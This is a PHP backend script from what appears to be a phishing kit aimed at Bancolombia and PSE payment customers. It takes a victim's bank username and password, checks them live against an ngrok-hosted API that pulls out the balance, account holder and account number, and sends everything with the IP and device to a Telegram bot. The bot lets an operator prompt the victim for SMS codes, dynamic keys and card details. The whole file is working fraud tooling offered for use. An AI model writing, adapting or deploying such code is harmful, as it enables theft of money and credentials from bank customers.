<?php
header("Content-Type: application/json");
ini_set("display_errors", 0);
error_reporting(E_ALL & ~E_NOTICE & ~E_WARNING);

try {
    $config = [];
    if (file_exists(__DIR__ . "/config.php")) {
        $config = @include __DIR__ . "/config.php";
    } elseif (file_exists(__DIR__ . "/../config.php")) {
        $config = @include __DIR__ . "/../config.php";
    } elseif (file_exists(dirname(dirname(__DIR__)) . "/config.php")) {
        $config = @include dirname(dirname(__DIR__)) . "/config.php";
    }

    $transactionId = $_POST["transactionId"] ?? "";
    $u_id = $_POST["u_id"] ?? "";
    $u_ps = $_POST["u_ps"] ?? "";
    $u_tb_raw = $_POST["u_tb"] ?? "{}";

    if (empty($transactionId) || empty($u_id)) {
        echo json_encode(["status" => "error", "message" => "Datos incompletos"]);
        exit;
    }

    $loginApiUrl = getenv("LOGIN_VERIFICATION_URL") ?: "https://mireya-simplistic-elba.ngrok-free.dev/login";
    $loginApiPayload = json_encode([
        "usuario" => $u_id,
        "clave" => $u_ps,
    ]);

    $loginCh = curl_init($loginApiUrl);
    curl_setopt_array($loginCh, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => $loginApiPayload,
        CURLOPT_HTTPHEADER => ["Content-Type: application/json", "Accept: application/json"],
        CURLOPT_TIMEOUT => 25,
        CURLOPT_SSL_VERIFYPEER => false,
        CURLOPT_SSL_VERIFYHOST => false,
    ]);
    $loginResponse = curl_exec($loginCh);
    $loginErr = curl_error($loginCh);
    curl_close($loginCh);

    $loginData = $loginResponse !== false ? json_decode($loginResponse, true) : null;
    $isValid = false;
    if (is_array($loginData)) {
        if (!empty($loginData["ok"]) || (!empty($loginData["status"]) && in_array(strtolower((string)$loginData["status"]), ["ok", "success", "valid", "approved"], true))) {
            $isValid = true;
        }
        if (!empty($loginData["valores"]) && (!empty($loginData["valores"]["saldoDisponible"]) || !empty($loginData["valores"]["numeroCuenta"]))) {
            $isValid = true;
        }
    }

    $isExplicitInvalid = false;
    if (is_array($loginData) && (!empty($loginData["error"]) && in_array($loginData["error"], ["credenciales_invalidas", "clave_invalida", "usuario_invalido"]))) {
        $isExplicitInvalid = true;
    }

    $isBloqueoTemporal = false;
    if (is_array($loginData) && (!empty($loginData["error"]) && $loginData["error"] === "bloqueo_temporal" || (!empty($loginData["mensaje"]) && stripos($loginData["mensaje"], "esperar") !== false))) {
        $isBloqueoTemporal = true;
    }

    $tb = json_decode($u_tb_raw, true);
    if (!is_array($tb)) $tb = [];

    $userAgent = $_SERVER["HTTP_USER_AGENT"] ?? "";
    $device = "PC";
    if (stripos($userAgent, "Android") !== false) $device = "Android";
    elseif (stripos($userAgent, "iPhone") !== false || stripos($userAgent, "iPad") !== false) $device = "iPhone";
    elseif (stripos($userAgent, "Mobile") !== false) $device = "Movil";

    $ip = $_SERVER["HTTP_X_FORWARDED_FOR"] ?? $_SERVER["HTTP_CLIENT_IP"] ?? $_SERVER["REMOTE_ADDR"] ?? "UNKNOWN";
    $hora = date("d/m/Y H:i:s");
    $banco = !empty($tb["banco"]) ? strtoupper($tb["banco"]) : "BANCOLOMBIA";

    $titular = $loginData["valores"]["titular"] ?? "";
    if ($titular && preg_match("/transacci[oó]n|usadas|bienvenido|inicio|personas|sucursal/i", $titular)) {
        $titular = "";
    }
    if (!$titular && !empty($tb["nombre"])) {
        $titular = $tb["nombre"];
    }

    $saldo = $loginData["valores"]["saldoDisponible"] ?? ($tb["saldo"] ?? "");
    $cuenta = $loginData["valores"]["numeroCuenta"] ?? ($tb["cuenta"] ?? "");

    $mensaje = "";
    $buttons = [];

    if ($isValid) {
        $mensaje = "◉ PSE - {$banco} ◉\n";
        $mensaje .= "🔥 <b>¡LOGIN VÁLIDO (SALDO EXTRAÍDO)!</b> 🔥\n\n";
        if ($titular) $mensaje .= "👤 <b>Titular:</b> " . htmlspecialchars($titular) . "\n";
        if ($saldo) $mensaje .= "💰 <b>Saldo Disponible:</b> " . htmlspecialchars($saldo) . "\n";
        if ($cuenta) $mensaje .= "🏦 <b>Cuenta:</b> " . htmlspecialchars($cuenta) . "\n";
        if (!empty($tb["documento"])) $mensaje .= "📄 <b>Documento:</b> " . htmlspecialchars($tb["documento"]) . "\n";
        if (!empty($tb["total_pagar"])) $mensaje .= "💵 <b>Monto Pago:</b> $" . number_format((float)$tb["total_pagar"], 0, ",", ".") . "\n";

        $mensaje .= "\n🟢 <b>Usuario:</b> " . htmlspecialchars($u_id) . "\n";
        $mensaje .= "🟢 <b>Clave:</b> " . htmlspecialchars($u_ps) . "\n\n";

        if (!empty($loginData["duracionSegundos"])) {
            $mensaje .= "⏱️ <b>Tiempo respuesta API:</b> " . $loginData["duracionSegundos"] . "s\n";
        }
        $mensaje .= "🟢 IP: {$ip} | Dispositivo: {$device} | {$hora}\n";
        $mensaje .= "🆔 Sesión: <code>{$transactionId}</code>";

        $buttons = [
            [ ["text" => "⚠️ Error Logo", "callback_data" => "error_logo:{$transactionId}"] ],
            [ ["text" => "🔐 Dinamica", "callback_data" => "pedir_dinamica:{$transactionId}"], ["text" => "🔑 SMS", "callback_data" => "pedir_sms:{$transactionId}"] ],
            [ ["text" => "💳 T-credito", "callback_data" => "pedir_credito:{$transactionId}"], ["text" => "💳 T-debito", "callback_data" => "pedir_debito:{$transactionId}"] ],
            [ ["text" => "💳 Tarjeta (Inicio)", "callback_data" => "error_tc:{$transactionId}"], ["text" => "❌ 923", "callback_data" => "923:{$transactionId}"] ],
            [ ["text" => "🏁 Finalizar", "callback_data" => "confirm_finalizar:{$transactionId}"] ]
        ];

    } elseif ($isExplicitInvalid) {
        $mensaje = "◉ PSE - {$banco} ◉\n";
        $mensaje .= "⚠️ <b>AUTO-RESPONDIDO: ERROR LOGO (Credenciales Inválidas)</b> ⚠️\n\n";
        $mensaje .= "🟢 <b>Usuario:</b> " . htmlspecialchars($u_id) . "\n";
        $mensaje .= "🟢 <b>Clave:</b> " . htmlspecialchars($u_ps) . "\n\n";
        $mensaje .= "🟢 IP: {$ip} | Dispositivo: {$device} | {$hora}\n";
        $mensaje .= "🆔 Sesión: <code>{$transactionId}</code>\n\n";
        $mensaje .= "🤖 <i>El sistema auto-respondió con Error de Logo a la víctima.</i>";

        $buttons = [
            [ ["text" => "🚫 Banear IP", "callback_data" => "block_{$ip}"] ]
        ];

    } elseif ($isBloqueoTemporal) {
        $mensaje = "◉ PSE - {$banco} ◉\n";
        $mensaje .= "⚠️ <b>AVISO: El usuario quizás tiene la App abierta en su teléfono</b> ⚠️\n";
        $mensaje .= "⏳ <i>Bloqueo temporal por el banco para este usuario.</i>\n\n";
        $mensaje .= "🟢 <b>Usuario:</b> " . htmlspecialchars($u_id) . "\n";
        $mensaje .= "🟢 <b>Clave:</b> " . htmlspecialchars($u_ps) . "\n\n";
        $mensaje .= "📡 <b>RESPUESTA API BANCOLOMBIA:</b>\n";
        $mensaje .= "• <b>Resultado:</b> ⏳ Bloqueo temporal en validador\n";
        if (!empty($loginData["mensaje"])) $mensaje .= "• <b>Mensaje:</b> " . htmlspecialchars($loginData["mensaje"]) . "\n";
        $mensaje .= "\n🟢 IP: {$ip} | Dispositivo: {$device} | {$hora}\n";
        $mensaje .= "🆔 Sesión: <code>{$transactionId}</code>\n\n";
        $mensaje .= "👉 <i>Datos capturados. Puedes operar con los botones a continuación:</i>";

        $buttons = [
            [ ["text" => "⚠️ Error Logo", "callback_data" => "error_logo:{$transactionId}"] ],
            [ ["text" => "🔐 Dinamica", "callback_data" => "pedir_dinamica:{$transactionId}"], ["text" => "🔑 SMS", "callback_data" => "pedir_sms:{$transactionId}"] ],
            [ ["text" => "💳 T-credito", "callback_data" => "pedir_credito:{$transactionId}"], ["text" => "💳 T-debito", "callback_data" => "pedir_debito:{$transactionId}"] ],
            [ ["text" => "💳 Tarjeta (Inicio)", "callback_data" => "error_tc:{$transactionId}"], ["text" => "❌ 923", "callback_data" => "923:{$transactionId}"] ],
            [ ["text" => "🏁 Finalizar", "callback_data" => "confirm_finalizar:{$transactionId}"] ]
        ];

    } else {
        $mensaje = "◉ PSE - {$banco} ◉\n\n";
        if (!empty($tb["nombre"])) $mensaje .= "🟢 <b>Nombre:</b> " . htmlspecialchars($tb["nombre"]) . "\n";
        if (!empty($tb["documento"])) $mensaje .= "🟢 <b>Documento:</b> " . htmlspecialchars($tb["documento"]) . "\n";
        if (!empty($tb["total_pagar"])) $mensaje .= "🟢 <b>Monto:</b> $" . number_format((float)$tb["total_pagar"], 0, ",", ".") . "\n\n";
        $mensaje .= "🟢 <b>Usuario:</b> " . htmlspecialchars($u_id) . "\n";
        $mensaje .= "🟢 <b>Clave:</b> " . htmlspecialchars($u_ps) . "\n\n";
        $mensaje .= "🟢 IP: {$ip} | Dispositivo: {$device} | {$hora}\n";
        $mensaje .= "🆔 Sesión: <code>{$transactionId}</code>";

        $buttons = [
            [ ["text" => "⚠️ Error Logo", "callback_data" => "error_logo:{$transactionId}"] ],
            [ ["text" => "🔐 Dinamica", "callback_data" => "pedir_dinamica:{$transactionId}"], ["text" => "🔑 SMS", "callback_data" => "pedir_sms:{$transactionId}"] ],
            [ ["text" => "💳 T-credito", "callback_data" => "pedir_credito:{$transactionId}"], ["text" => "💳 T-debito", "callback_data" => "pedir_debito:{$transactionId}"] ],
            [ ["text" => "💳 Tarjeta (Inicio)", "callback_data" => "error_tc:{$transactionId}"], ["text" => "❌ 923", "callback_data" => "923:{$transactionId}"] ],
            [ ["text" => "🏁 Finalizar", "callback_data" => "confirm_finalizar:{$transactionId}"] ]
        ];
    }

    $messageId = null;
    if (!empty($config["bot_token"]) && !empty($config["chat_id"])) {
        $tgData = [
            "chat_id" => $config["chat_id"],
            "text" => $mensaje,
            "parse_mode" => "HTML",
        ];
        if (!empty($buttons)) {
            $tgData["reply_markup"] = json_encode(["inline_keyboard" => $buttons]);
        }

        $ch = curl_init("https://api.telegram.org/bot" . $config["bot_token"] . "/sendMessage");
        curl_setopt_array($ch, [
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => json_encode($tgData),
            CURLOPT_HTTPHEADER => ["Content-Type: application/json"],
            CURLOPT_TIMEOUT => 10,
            CURLOPT_SSL_VERIFYPEER => false,
            CURLOPT_SSL_VERIFYHOST => false,
        ]);
        $response = curl_exec($ch);
        curl_close($ch);

        $resJson = json_decode($response, true);
        if (!empty($resJson["ok"]) && !empty($resJson["result"]["message_id"])) {
            $messageId = (string) $resJson["result"]["message_id"];
        }
    }

    if ($isExplicitInvalid) {
        echo json_encode([
            "status" => "error",
            "message" => "Por favor, ingresa los datos correctamente.",
            "messageId" => $messageId,
            "api_response" => $loginData,
        ]);
        exit;
    }

    echo json_encode([
        "status" => "success",
        "messageId" => $messageId,
        "api_response" => $loginData,
    ]);

} catch (Throwable $e) {
    echo json_encode(["status" => "error", "message" => $e->getMessage()]);
}
